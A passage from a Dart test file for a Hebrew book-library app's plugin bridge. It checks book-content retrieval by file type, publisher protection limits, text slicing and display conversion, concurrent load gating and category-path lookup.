        path: '/tmp/pdf.pdf',
        categoryId: 300,
        fileType: 'pdf',
      );

      final library = Library(
        categories: [
          Category(
            title: 'בדיקה',
            description: '',
            shortDescription: '',
            order: 0,
            subCategories: const [],
            books: [textBookDocx, textBookTxt, pdfBookEntry],
            parent: null,
          ),
        ],
      );
      DataRepository.instance.library = Future.value(library);

      // 2. תוספי תוכן ל-LibraryProviderManager: נשים מיפויים שמדמים מצב של
      //    משתמש עם seforim.db בלבד (אין קבצי טקסט נפרדים בדיסק). הבאג היה
      //    ש-DataRepository.getBookText ניגש עם fileType='txt' כברירת מחדל
      //    גם כשה-TextBook הוא docx.
      final docxKey = BookCompositeKey.create(
        title: 'ספר-docx',
        categoryId: 100,
        fileType: 'docx',
      );
      final docxFakeTxtKey = BookCompositeKey.create(
        title: 'ספר-docx',
        categoryId: 100,
        fileType: 'txt',
      );
      final txtKey = BookCompositeKey.create(
        title: 'ספר-txt',
        categoryId: 200,
        fileType: 'txt',
      );
      final pdfFallbackKey = BookCompositeKey.create(
        title: 'ספר-pdf',
        categoryId: 300,
        fileType: 'txt',
      );
      final loneTxtKey = BookCompositeKey.create(
        title: 'שלא-בקטלוג',
        categoryId: 999,
        fileType: 'txt',
      );
      final sliceableKey = BookCompositeKey.create(
        title: 'ספר-לחיתוך',
        categoryId: 400,
        fileType: 'txt',
      );

      fakeProvider = _FakeBookProvider({
        docxKey: 'תוכן docx של הספר - נכון',
        docxFakeTxtKey: 'תוכן TXT שגוי - לא היה צריך להגיע לכאן עבור ספר-docx',
        txtKey: 'תוכן txt רגיל',
        pdfFallbackKey: 'תוכן fallback של ה-pdf',
        loneTxtKey: 'תוכן fallback של ספר שאינו בקטלוג',
        sliceableKey: 'ABCDEFGHIJKLMNOP',
      });

      LibraryProviderManager.instance.seedMappingsForTesting(
        mapping: {
          docxKey: fakeProvider,
          docxFakeTxtKey: fakeProvider,
          txtKey: fakeProvider,
          pdfFallbackKey: fakeProvider,
          loneTxtKey: fakeProvider,
          sliceableKey: fakeProvider,
        },
        providers: [fakeProvider],
      );

      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    tearDown(() {
      LibraryProviderManager.instance.resetForTesting();
    });

    test('ספר עם הגבלת מו"ל — התוכן אינו נמסר לתוסף', () async {
      final protectedAdapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          bookProtectionResolver: (book) async => book.title == 'ספר-txt'
              ? const BookProtection(level: 1)
              : BookProtection.none,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
      addTearDown(protectedAdapter.dispose);

      await expectLater(
        protectedAdapter.execute('library', 'getBookContent', {
          'bookId': 'ספר-txt',
        }),
        throwsA(
          predicate((e) => e.toString().contains('error.forbidden')),
        ),
      );
      expect(
        await protectedAdapter.execute('library', 'getBookContent', {
          'bookId': 'ספר-docx',
        }),
        'תוכן docx של הספר - נכון',
      );
    });

    test('getBookProtections — מה מותר לכל ספר, כולל מפרש לפי כותרת', () async {
      final protectedAdapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          bookProtectionResolver: (book) async => switch (book.title) {
            'ספר-txt' => const BookProtection(level: 1),
            'מפרש מוגן' => const BookProtection(level: 2),
            _ => BookProtection.none,
          },
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
      addTearDown(protectedAdapter.dispose);

      final result = await protectedAdapter.execute(
        'library',
        'getBookProtections',
        {
          'items': [
            {'bookId': 'ספר-txt'},
            {'bookId': 'ספר-docx'},
            {'title': 'מפרש מוגן', 'categoryId': 12},
          ],
        },
      ) as List;

      expect(result[0], {
        'level': 1,
        'textAvailable': false,
        'editableExport': false,
        'pdfExport': true,
        'copyLimit': 40,
        'printLimit': null,
      });
      expect(result[1]['level'], 0);
      expect(result[1]['editableExport'], isTrue);
      expect(result[2]['level'], 2);
      expect(result[2]['pdfExport'], isFalse);
      expect(result[2]['printLimit'], 40);

      expect(
        () => protectedAdapter.execute('library', 'getBookProtections', {}),
        throwsA(
          predicate((e) => e.toString().contains('error.invalid_params')),
        ),
      );
      expect(
        () => protectedAdapter.execute('library', 'getBookProtections', {
          'items': ['לא אובייקט'],
        }),
        throwsA(
          predicate((e) => e.toString().contains('error.invalid_params')),
        ),
      );
    });

    test('קורא מקושר לספר מוגן — getBookContent נחסם לפי מצב הקורא', () async {
      final book = TextBook(title: 'מוגן', categoryId: 503, id: 779);
      final tab = TextBookTab(book: book, index: 0);
      addTearDown(tab.dispose);
      tab.bloc.emit(
        TextBookLoaded.initial(
          book: book,
          index: 0,
          showLeftPane: false,
          splitView: false,
        ).copyWith(protection: const BookProtection(level: 1)),
      );
      final boundAdapter = readerAdapter(tab);
      addTearDown(boundAdapter.dispose);

      await expectLater(
        boundAdapter.execute('library', 'getBookContent', {
          ...PluginBookIdentity.toJsonWithUid(book),
        }),
        throwsA(
          predicate((e) => e.toString().contains('error.forbidden')),
        ),
      );
    });

    test(
      'bound book absent from visible catalog retains identity and display source lines',
      () async {
        const raw = 'אָב<br>גָד,\nשָׁלוֹם\nדף ב';
        final book = TextBook(title: 'מוסתר', categoryId: 501, id: 777);
        final key = BookCompositeKey.create(
          title: book.title,
          categoryId: 501,
          fileType: 'txt',
        );
        final provider = _FakeBookProvider({key: raw});
        LibraryProviderManager.instance.seedMappingsForTesting(
          mapping: {key: provider},
          providers: [provider],
        );
        final tab = TextBookTab(book: book, index: 0);
        addTearDown(tab.dispose);
        tab.bloc.emit(
          TextBookLoaded.initial(
            book: book,
            index: 0,
            showLeftPane: false,
            splitView: false,
          ).copyWith(removeNikud: true, removePunctuation: true),
        );
        final boundAdapter = readerAdapter(tab);
        final identity = PluginBookIdentity.toJsonWithUid(book);
        expect(
          await boundAdapter.execute('library', 'getBookContent', {
            ...identity,
            'limit': 5000,
          }),
          raw,
        );
        final display = await boundAdapter.execute(
          'library',
          'getBookContent',
          {
            ...identity,
            'limit': 5000,
            'textReaderDisplay': true,
          },
        ) as String;
        expect(display.split('\n'), hasLength(3));
        expect(display.split('\n')[1], 'שלום');
        expect(display.split('\n')[2], 'דף ב');
        expect(display.split('\n').first, 'אב גד');
        final fragments = <String>[];
        for (var offset = 0; offset < display.length; offset += 3) {
          fragments.add(
            await boundAdapter.execute('library', 'getBookContent', {
              ...identity,
              'offset': offset,
              'limit': 3,
              'textReaderDisplay': true,
            }) as String,
          );
        }
        expect(fragments.join(), display);
        tab.bloc.emit(
          (tab.bloc.state as TextBookLoaded).copyWith(removeNikud: false),
        );
        final vocalized = await boundAdapter.execute(
          'library',
          'getBookContent',
          {
            ...identity,
            'limit': 5000,
            'textReaderDisplay': true,
          },
        ) as String;
        expect(vocalized, contains('שָׁלוֹם'));
        expect(vocalized.split('\n'), hasLength(3));
      },
    );

    test(
      'display conversion yields and concurrent profiles retain their own content',
      () async {
        final raw = List.filled(5000, 'אָב, שָׁלוֹם יהוה<br>סוף').join('\n');
        final book = TextBook(title: 'מקביל', categoryId: 502, id: 778);
        final key = BookCompositeKey.create(
          title: book.title,
          categoryId: 502,
          fileType: 'txt',
        );
        final provider = _FakeBookProvider({key: raw});
        LibraryProviderManager.instance.seedMappingsForTesting(
          mapping: {key: provider},
          providers: [provider],
        );
        final tab = TextBookTab(book: book, index: 0);
        addTearDown(tab.dispose);
        final loaded = TextBookLoaded.initial(
          book: book,
          index: 0,
          showLeftPane: false,
          splitView: false,
        );
        tab.bloc.emit(
          loaded.copyWith(removeNikud: true, removePunctuation: true),
        );
        final boundAdapter = readerAdapter(tab);
        addTearDown(boundAdapter.dispose);
        final identity = PluginBookIdentity.toJsonWithUid(book);
        await boundAdapter.execute('library', 'getBookContent', {
          ...identity,
          'limit': 1,
        });
        final request = {...identity, 'limit': 5000, 'textReaderDisplay': true};
        var firstCompleted = false;
        final first = boundAdapter
            .execute('library', 'getBookContent', request)
            .then((value) {
              firstCompleted = true;
              return value;
            });
        await Future<void>.delayed(Duration.zero);
        expect(
          firstCompleted,
          isFalse,
          reason: 'conversion must let the UI event loop advance',
        );
        tab.bloc.emit(loaded);
        final second = boundAdapter.execute(
          'library',
          'getBookContent',
          request,
        );
        final sameProfile = boundAdapter.execute(
          'library',
          'getBookContent',
          request,
        );
        final results = await Future.wait([first, second, sameProfile]);
        String expected(TextDisplayProfile profile) => raw
            .split('\n')
            .map(
              (line) => applyTextDisplayProfile(
                line,
                profile,
              ).replaceAll('\n', '<br>'),
            )
            .join('\n')
            .substring(0, 5000);
        expect(
          results[0],
          expected(
            loaded
                .copyWith(removeNikud: true, removePunctuation: true)
                .bodyDisplayProfile,
          ),
        );
        expect(results[1], expected(loaded.bodyDisplayProfile));
        expect(results[0], isNot(contains('אָב')));
        expect(results[0], isNot(contains(',')));
        expect(results[1], contains('אָב, שָׁלוֹם'));
        expect(results[2], results[1]);
        expect(
          results.every((result) => !(result as String).contains('יהוה')),
          isTrue,
        );
        expect((results[1] as String).split('\n').length, greaterThan(1));
      },
    );

    test('זורק כש-bookId חסר', () async {
      await expectLater(
        adapter.execute('library', 'getBookContent', const {}),
        throwsA(
          predicate(
            (e) => e.toString().contains('error.not_found'),
            'message contains error.not_found',
          ),
        ),
      );
    });

    test('TextBook עם fileType=docx מנותב דרך TextBookRepository עם ה-fileType '
        'הנכון (תיקון d94133731)', () async {
      // הבאג: הקוד הישן קרא ל-DataRepository.getBookText שמשתמש ב-fileType=
      // 'txt' כברירת מחדל. עבור משתמש עם seforim.db בלבד, זה היה מחזיר
      // נתון שגוי (או תוכן txt שאינו קיים, או כשל). התיקון: שימוש ב-
      // TextBookRepository שלוקח את ה-fileType מ-metadata של ה-TextBook.
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-docx',
      });

      expect(result, 'תוכן docx של הספר - נכון');
      expect(
        result,
        isNot(contains('שגוי')),
        reason: 'אסור שהקוד יפול חזרה ל-fileType=txt לספר docx',
      );
    });

    test(
      'TextBook עם fileType=txt עובר דרך TextBookRepository כרגיל',
      () async {
        final result = await adapter.execute(
          'library',
          'getBookContent',
          const {'bookId': 'ספר-txt'},
        );

        expect(result, 'תוכן txt רגיל');
      },
    );

    test('ספר שאינו בקטלוג נופל ל-DataRepository.getBookText (ברירת המחדל '
        'fileType=txt)', () async {
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'שלא-בקטלוג',
      });

      expect(result, 'תוכן fallback של ספר שאינו בקטלוג');
    });

    test(
      'PdfBook בקטלוג (לא TextBook) נופל ל-DataRepository.getBookText',
      () async {
        // ה-discriminator הוא `cataloged is TextBook`. PdfBook נכשל בבדיקה
        // ולכן נכנס לענף ה-else במקום ל-TextBookRepository.
        final result = await adapter.execute(
          'library',
          'getBookContent',
          const {'bookId': 'ספר-pdf'},
        );

        expect(result, 'תוכן fallback של ה-pdf');
      },
    );

    test('title כ-alias ל-bookId נתמך (תאימות לאחור)', () async {
      final result = await adapter.execute('library', 'getBookContent', const {
        'title': 'ספר-txt',
      });

      expect(result, 'תוכן txt רגיל');
    });

    test('offset חותך מתחילת הטקסט כשלא ניתן section', () async {
      // טקסט "ABCDEFGHIJKLMNOP" באורך 16, offset=4 — מתחיל מ-'E'.
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'offset': 4,
        'limit': 5,
      });

      expect(result, 'EFGHI');
    });

    test('limit שולט בגודל המקטע המוחזר', () async {
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'limit': 3,
      });

      expect(result, 'ABC');
    });

    test('section + offset: ה-offset נספר יחסית למיקום ה-section, לא לתחילת '
        'הטקסט (תיקון 00ccfa63d)', () async {
      // טקסט "ABCDEFGHIJKLMNOP". section='C' נמצא ב-index 2.
      // offset=3 פירושו 3 תווים אחרי 'C', כלומר מתחילים מ-index 5 ('F').
      // הקוד הישן התעלם מה-offset כש-section ניתן (startIndex = idx בלבד).
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'section': 'C',
        'offset': 3,
        'limit': 4,
      });

      expect(
        result,
        'FGHI',
        reason: 'section ב-index 2 + offset 3 → התחלה ב-index 5',
      );
    });

    test(
      'section ב-offset=0 מתחיל מהמיקום של section (התנהגות שלא השתנתה)',
      () async {
        final result = await adapter.execute(
          'library',
          'getBookContent',
          const {
            'bookId': 'ספר-לחיתוך',
            'section': 'D',
            'offset': 0,
            'limit': 3,
          },
        );

        expect(result, 'DEF');
      },
    );

    test('section שלא נמצא מתעלם וחוזר ל-offset רגיל מתחילת הטקסט', () async {
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'section': 'XYZ',
        'offset': 2,
        'limit': 3,
      });

      expect(
        result,
        'CDE',
        reason: 'section שלא נמצא → startIndex נשאר offset (2)',
      );
    });

    test('limit > 5000 חתוך ל-5000', () async {
      // לוקחים תוכן קצר ולכן באמת הקליפ יהיה אורך הטקסט.
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'limit': 99999,
      });

      // limit מקבוע ל-5000, end = (0 + 5000).clamp(0, 16) = 16 → כל הטקסט
      expect(result, 'ABCDEFGHIJKLMNOP');
    });

    test('offset החורג מהאורך מקובע לסוף הטקסט (clamp)', () async {
      final result = await adapter.execute('library', 'getBookContent', const {
        'bookId': 'ספר-לחיתוך',
        'offset': 999,
        'limit': 5,
      });

      expect(result, '');
    });

    group('טעינת ספר שלם בקריאות מקבילות', () {
      late _CountingTextBookRepository repository;
      late List<TextBook> books;
      late PluginBridgeAdapter bookAdapter;

      PluginBridgeAdapter buildAdapter(
        TextBookRepository textBooks, {
        String instanceId = PluginInstanceIds.defaultForeground,
        String pluginId = 'test.plugin',
        Future<BookProtection> Function(Book)? checkProtection,
      }) {
        final adapter = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['library.read'],
            pluginId: pluginId,
          ),
          instanceId: instanceId,
          dependencies: PluginBridgeDependencies(
            historyBloc: _MockHistoryBloc(),
            tabsBloc: _StubTabsBloc(),
            navigationBloc: _MockNavigationBloc(),
            calendarCubit: _StubCalendarCubit(
              _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
            ),
            workspaceBloc: _MockWorkspaceBloc(),
            searchRepository: _MockSearchRepository(),
            personalNotesRepository: _MockPersonalNotesRepository(),
            bookOpenCoordinator: _MockBookOpenCoordinator(),
            themePayloadBuilder: () => <String, dynamic>{},
            showConfirmDialog: ({required title, required content}) async =>
                true,
            showWarningDialog: ({
              required title,
              required content,
              required subtitle,
            }) async => true,
            bookProtectionResolver:
                checkProtection ?? ((_) async => BookProtection.none),
            textBookRepository: textBooks,
          ),
          pluginRepository: _StubPluginRegistryRepository(),
        );
        addTearDown(adapter.dispose);
        return adapter;
      }

      setUp(() {
        books = [
          for (var i = 0; i < 7; i++)
            TextBook(title: 'ספר מקביל $i', categoryId: 700, fileType: 'txt'),
        ];
        DataRepository.instance.library = Future.value(
          Library(
            categories: [
              Category(
                title: 'מקביל',
                description: '',
                shortDescription: '',
                order: 0,
                subCategories: const [],
                books: books,
                parent: null,
              ),
            ],
          ),
        );
        PluginBookContentGate.resetForTesting();
        addTearDown(PluginBookContentGate.resetForTesting);
        repository = _CountingTextBookRepository();
        bookAdapter = buildAdapter(repository);
      });

      Future<String> load(
        TextBook book, {
        int offset = 0,
        int limit = 1000,
        PluginBridgeAdapter? adapter,
      }) async => (await (adapter ?? bookAdapter).execute(
        'library',
        'getBookContent',
        {
          'bookId': book.title,
          'offset': offset,
          'limit': limit,
          'rawDivineNames': true,
        },
      )) as String;

      test('ספרים אחרים אינם דוחקים טעינה פעילה של אותו ספר', () async {
        final gate = Completer<void>();
        addTearDown(() {
          if (!gate.isCompleted) gate.complete();
        });
        for (final book in books) {
          repository.gates[book.title] = gate.future;
        }
        final reads = [for (final book in books) load(book)];
        final chunks = [
          for (var offset = 0; offset < 20; offset++)
            load(books.first, offset: offset, limit: 1),
        ];
        await pumpEventQueue();
        gate.complete();

        expect(await Future.wait(reads), [
          for (final book in books) 'תוכן של ${book.title}',
        ]);
        expect((await Future.wait(chunks)).join(), 'תוכן של ספר מקביל 0');
        expect(repository.loads, books.length);
      });

      test('תוסף סורק מוגבל, ותוסף אחר לא ממתין מאחורי התור שלו', () async {
        final gate = Completer<void>();
        final blocked = books.take(4);
        for (final book in blocked) {
          repository.gates[book.title] = gate.future;
        }
        final pending = [for (final book in blocked) load(book)];
        await pumpEventQueue();
        final otherRepository = _CountingTextBookRepository();
        final other = buildAdapter(otherRepository, pluginId: 'other.plugin');
        String? fastResult;
        final fast = load(
          books.last,
          adapter: other,
        ).then((result) => fastResult = result);
        try {
          await pumpEventQueue();
          expect(repository.loads, PluginBookContentGate.maxConcurrentLoads);
          expect(fastResult, 'תוכן של ${books.last.title}');
        } finally {
          gate.complete();
          await Future.wait([...pending, fast]);
        }
        expect(repository.loads, 4);
        final plugins =
            PluginBookContentGate.diagnostics!['plugins']
                as Map<String, Object>;
        expect(plugins['test.plugin'], {'active': 0, 'peak': 4, 'calls': 4});
        expect(plugins['other.plugin'], {'active': 0, 'peak': 1, 'calls': 1});
      });

      test('מתקשר שהצטרף לטעינה שפגה בתור טוען בתקציב שלו', () async {
        final gate = Completer<void>();
        addTearDown(() {
          if (!gate.isCompleted) gate.complete();
        });
        final blocked = books.skip(1).take(2).toList();
        for (final book in blocked) {
          repository.gates[book.title] = gate.future;
        }
        final pending = [for (final book in blocked) load(book)];
        await pumpEventQueue();
        final book = books.first;
        // התקציב של המתקשר הראשון כמעט נגמר כשהוא נכנס לתור.
        final first = runZoned(
          () => bookAdapter.execute('library', 'getBookContent', {
            'bookId': book.title,
            'rawDivineNames': true,
          }),
          zoneSpecification: ZoneSpecification(
            createTimer: (self, parent, zone, duration, callback) =>
                parent.createTimer(
                  zone,
                  duration > const Duration(seconds: 1)
                      ? const Duration(milliseconds: 20)
                      : duration,
                  callback,
                ),
          ),
        );
        final firstFailed = expectLater(
          first,
          throwsA(predicate((e) => e.toString().contains('error.timeout'))),
        );
        await pumpEventQueue();
        final joined = load(book);
        await firstFailed;
        gate.complete();
        expect(await joined, 'תוכן של ${book.title}');
        await Future.wait(pending);
      });

      test('שחרור הדף של המתאם (גם ב-dispose) מבטל את הממתינות שלו', () async {
        final gate = Completer<void>();
        final blocked = books.take(2).toList();
        for (final book in blocked) {
          repository.gates[book.title] = gate.future;
        }
        final pending = [for (final book in blocked) load(book)];
        await pumpEventQueue();
        final otherRepository = _CountingTextBookRepository();
        final closing = buildAdapter(otherRepository, instanceId: 'second');
        final queued = expectLater(
          load(books[2], adapter: closing),
          throwsA(predicate((e) => e.toString().contains('error.unavailable'))),
        );
        await pumpEventQueue();
        closing.releaseRuntime();
        await queued;
        gate.complete();
        await Future.wait(pending);
        expect(otherRepository.loads, 0);
        expect(await load(books[3]), 'תוכן של ${books[3].title}');
      });

      test('בקשה מדף שנסגר בזמן בדיקת ההגנה אינה מתחילה קריאה', () async {
        final protectionStarted = Completer<void>();
        final protection = Completer<BookProtection>();
        final closing = buildAdapter(
          repository,
          checkProtection: (_) {
            protectionStarted.complete();
            return protection.future;
          },
        );
        final request = load(books.first, adapter: closing);
        await protectionStarted.future;

        closing.releaseRuntime();
        protection.complete(BookProtection.none);

        await expectLater(
          request,
          throwsA(predicate((e) => e.toString().contains('error.unavailable'))),
        );
        expect(repository.loads, 0);
      });

      test('טעינה מחדש בזמן בדיקת הרשאה מבטלת את הקריאה הישנה', () async {
        final permission = Completer<void>();
        final request = bookAdapter.withWindowDependencies(
          () async {
            await permission.future;
            return load(books.first);
          },
          domain: 'library',
          rpcAction: 'getBookContent',
        );

        bookAdapter.releaseBookContentPage();
        permission.complete();

        await expectLater(
          request,
          throwsA(predicate((e) => e.toString().contains('error.unavailable'))),
        );
        expect(repository.loads, 0);
        expect(await load(books.first), 'תוכן של ${books.first.title}');
      });

      test(
        'טעינה מחדש מבטלת ממתינים ושומרת את המכסה של הקריאות שרצות',
        () async {
          final gate = Completer<void>();
          final blocked = books.take(2).toList();
          for (final book in blocked) {
            repository.gates[book.title] = gate.future;
          }
          final active = [for (final book in blocked) load(book)];
          final queued = expectLater(
            load(books[2]),
            throwsA(
              predicate((e) => e.toString().contains('error.unavailable')),
            ),
          );
          await pumpEventQueue();

          bookAdapter.releaseBookContentPage();
          await queued;

          final fresh = load(books[3]);
          await pumpEventQueue();
          expect(repository.loads, 2);
          expect(PluginBookContentGate.runningLoadsForTesting, 2);

          gate.complete();
          await Future.wait([...active, fresh]);
          expect(repository.loads, 3);
          expect(PluginBookContentGate.runningLoadsForTesting, 0);
        },
      );

      test('טעינה משותפת שנכשלה ניתנת לניסיון חוזר', () async {
        final book = books.first;
        final gate = Completer<void>();
        repository.gates[book.title] = gate.future;
        repository.failures = 1;
        final failed = [
          expectLater(load(book), throwsStateError),
          expectLater(load(book), throwsStateError),
        ];
        await pumpEventQueue();
        gate.complete();
        await Future.wait(failed);

        expect(repository.loads, 1);
        expect(await load(book), 'תוכן של ${book.title}');
        expect(repository.loads, 2);
      });

      test('כל מופע של התוסף מנהל טעינות משלו', () async {
        final book = books.first;
        final gate = Completer<void>();
        final otherRepository = _CountingTextBookRepository();
        final other = buildAdapter(otherRepository, instanceId: 'second');
        repository.gates[book.title] = gate.future;
        final pending = load(book);
        await pumpEventQueue();
        try {
          expect(await load(book, adapter: other), 'תוכן של ${book.title}');
          expect(otherRepository.loads, 1);
        } finally {
          gate.complete();
          await pending;
        }
      });

      test('טעינה מ-WebView ששוחרר אינה דורסת תוכן של מופע ששוחזר', () async {
        final book = books.first;
        final gate = Completer<void>();
        repository.gates[book.title] = gate.future;
        repository.contents[book.title] = 'ישן';
        final old = load(book);
        await pumpEventQueue();

        bookAdapter.releaseRuntime();
        repository.gates.remove(book.title);
        repository.contents[book.title] = 'חדש';
        final restored = load(book);
        try {
          await pumpEventQueue();
          expect(repository.loads, 2);
        } finally {
          gate.complete();
          await Future.wait([old, restored]);
        }

        expect(await old, 'ישן');
        expect(await restored, 'חדש');
        expect(await load(book), 'חדש');
        expect(repository.loads, 2);
      });

      test('תקציב השיתוף כולל בדיקת הרשאה ומאפשר ניסיון חוזר', () async {
        const preflightTime = Duration(milliseconds: 20);
        final book = books.first;
        final gate = Completer<void>();
        final protectionStarted = Completer<void>();
        final protection = Completer<BookProtection>();
        bookAdapter = buildAdapter(
          repository,
          checkProtection: (_) {
            if (!protectionStarted.isCompleted) protectionStarted.complete();
            return protection.future;
          },
        );
        repository.gates[book.title] = gate.future;
        repository.contents[book.title] = 'ישן';
        final timers = <(Duration, void Function())>[];
        final old = runZoned(
          () => load(book),
          zoneSpecification: ZoneSpecification(
            createTimer: (self, parent, zone, duration, callback) {
              timers.add((duration, callback));
              return parent.createTimer(zone, duration, callback);
            },
          ),
        );
        Future<String>? retried;
        try {
          await protectionStarted.future;
          await Future<void>.delayed(preflightTime);
          protection.complete(BookProtection.none);
          await pumpEventQueue();
          expect(repository.loads, 1);
          // רק טיימר השיתוף נמדד מהתקציב שנשאר; טיימר התקיעה הוא קבוע.
          final (sharingBudget, expire) = timers.singleWhere(
            (timer) => timer.$1 < kPluginDefaultRpcTimeout,
          );
          expect(
            sharingBudget,
            lessThanOrEqualTo(kPluginDefaultRpcTimeout - preflightTime),
          );
          expire();

          repository.gates.remove(book.title);
          repository.contents[book.title] = 'חדש';
          retried = load(book);
          await pumpEventQueue();
          expect(repository.loads, 2);
        } finally {
          gate.complete();
          await Future.wait([old, ?retried]);
        }

        expect(await old, 'ישן');
        expect(await retried, 'חדש');
        expect(await load(book), 'חדש');
        expect(repository.loads, 2);
      });

      test('המטמון שומר רק את ארבע הטעינות האחרונות', () async {
        for (final book in books.take(4)) {
          await load(book);
        }
        await load(books.first);
        await load(books[4]);
        expect(repository.loads, 5);

        await load(books.first);
        expect(repository.loads, 5);
        await load(books[1]);
        expect(repository.loads, 6);
      });
    });
  });

  group('PluginBridgeAdapter.library.resolveCategoryPaths', () {
    late PluginBridgeAdapter adapter;

    setUp(() {
      final library = Library(
        categories: [
          Category(
            title: 'בדיקה',
            description: '',
            shortDescription: '',
            order: 0,
            subCategories: const [],
            books: [
              TextBook(
                id: 42,
                title: 'בראשית',
                categoryId: 1,
                fileType: 'txt',
                categoryPath: '/תנך/תורה',
              ),
              PdfBook(
                id: 7,
                title: 'שולחן ערוך',
                path: '/tmp/shulchan.pdf',
                categoryId: 2,
                fileType: 'pdf',
              ),
            ],
            parent: null,
          ),
        ],
      );
      DataRepository.instance.library = Future.value(library);

      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.books.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    test('מחזיר נתיבים מיושרים לסדר הקלט, עם null למזהה לא מוכר', () async {
      final result = await adapter.execute(
        'library',
        'resolveCategoryPaths',
        const {
          'ids': [42, 9999, 7, 'לא-מספר'],
        },
      );

      expect(result, isA<List>());
      final paths = result as List;
      expect(paths, hasLength(4));
      expect(paths[0], '/תנך/תורה');
      expect(paths[1], isNull);
      // ספר בלי categoryPath — נפתר לפי עץ הקטגוריות או null; לא זורק.
      expect(paths[3], isNull);
    });

    test('קלט שאינו מערך או גדול מדי — נדחה', () async {
      await expectLater(
        adapter.execute('library', 'resolveCategoryPaths', const {
          'ids': 'not-a-list',
        }),
        throwsA(
          predicate(
            (e) =>
                e.toString().contains('error.invalid_params') &&
                e.toString().contains('ids must be an array'),
            'message contains error.invalid_params + ids must be an array',
          ),
        ),
      );
      await expectLater(
        adapter.execute('library', 'resolveCategoryPaths', {
          'ids': List<int>.filled(20001, 1),
        }),
        throwsA(
          predicate(
            (e) =>
                e.toString().contains('error.invalid_params') &&
                e.toString().contains('ids must be an array'),
            'message contains error.invalid_params + ids must be an array',
          ),
        ),
      );
    });
  });

  group('PluginBridgeAdapter.library.getTree / getBooksPage', () {
    late PluginBridgeAdapter adapter;

    setUp(() {
      // עץ דו-שכבתי: תנך -> {ספר בראשית טקסט} ו-ראשונים -> {רשי PDF}.
      final genesis = TextBook(title: 'בראשית', categoryId: 1, fileType: 'txt')
        ..author = 'משה רבנו'
        ..topics = 'תורה';
      final rashi = PdfBook(
        title: 'רשי',
        path: '/tmp/rashi.pdf',
        categoryId: 2,
        fileType: 'pdf',
      );

      final tanach = Category(
        title: 'תנך',
        description: '',
        shortDescription: '',
        order: 0,
        subCategories: [],
        books: [genesis],
        parent: null,
      );
      final rishonim = Category(
        title: 'ראשונים',
        description: '',
        shortDescription: '',
        order: 1,
        subCategories: const [],
        books: [rashi],
        parent: tanach,
      );
      tanach.subCategories.add(rishonim);

      final library = Library(categories: [tanach]);
      // קישור parent של הקטגוריה העליונה לספרייה (כפי שנבנה בקטלוג האמיתי)
      // כדי שחישוב ה-path יעבוד נכון.
      tanach.parent = library;
      DataRepository.instance.library = Future.value(library);

      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['library.books.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
